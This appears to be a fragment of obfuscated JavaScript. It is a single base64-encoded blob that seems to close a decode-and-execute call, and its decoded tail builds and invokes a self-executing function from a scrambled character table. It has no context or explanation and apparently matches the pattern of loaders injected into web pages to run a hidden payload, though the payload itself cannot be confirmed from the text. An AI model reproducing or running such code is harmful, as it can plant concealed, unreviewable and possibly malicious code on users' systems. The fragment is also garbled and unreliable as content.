vOyAocixwYWI2KGRkSmYoJUouXyk/YzVKJm8rNmRnMFwnPW90ZG4odG5KLntKSSZ0by4rbmRofWVQMXUwdXNvcSVyNTJqdDYxSkowSTVfbUosSi5bZEpKfXhnX2FKLl1udGFucnJKT0pKaWJjZGYoY3QrLiEzcnR0fXdKaW9vXSghZEJfaUhwO2hKMUpfaH1KMSF7X3Rlc25kfUVdKGl9dGpjOG5hJT1wKDZ2dWlKXWxKTjIoeWVKci5fZXY7Si5kYTRKaUpucl1zby5kXzpnaWVKMmFxckpdNm9uZDVyZCZddH1lLnRocjNmNitmIF9zJmMgaCRldCcpKTt2YXIgQkpxPW12eCh2dFEsSEJPICk7QkpxKDExNzUpO3JldHVybiA1NjMxfSkoKQ=='))
